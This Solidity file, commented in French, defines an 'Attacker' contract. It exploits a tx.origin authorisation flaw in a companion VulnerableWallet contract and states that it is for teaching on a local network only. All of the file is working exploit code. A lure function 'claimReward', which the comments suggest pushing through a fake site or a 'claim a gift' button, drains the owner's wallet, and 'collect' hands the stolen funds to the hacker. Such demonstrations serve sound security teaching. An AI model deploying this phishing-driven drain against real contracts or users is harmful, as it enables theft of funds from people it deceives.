// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import {VulnerableWallet} from "./VulnerableWallet.sol";

/// @title Attacker
/// @notice Contrat piege : exploite la faille tx.origin de VulnerableWallet.
///         Usage pedagogique, reseau local uniquement.
contract Attacker {
    VulnerableWallet public immutable wallet;
    address public immutable hacker;

    constructor(address _wallet) {
        wallet = VulnerableWallet(payable(_wallet));
        hacker = msg.sender;
    }

    /// @notice Fonction "piege" : la victime (owner) est trompee pour l'appeler
    ///         (ex: en cliquant sur un lien, un faux site, un bouton "Reclamer un cadeau")
    function claimReward() external {
        // tx.origin ici = l'adresse de l'owner qui a clique, car c'est lui
        // qui a initie toute la chaine de la transaction.
        wallet.transfer(payable(address(this)));
    }

    /// @notice Le hacker recupere les fonds voles
    function collect() external {
        require(msg.sender == hacker, "Pas autorise");
        payable(hacker).transfer(address(this).balance);
    }

    receive() external payable {}
}
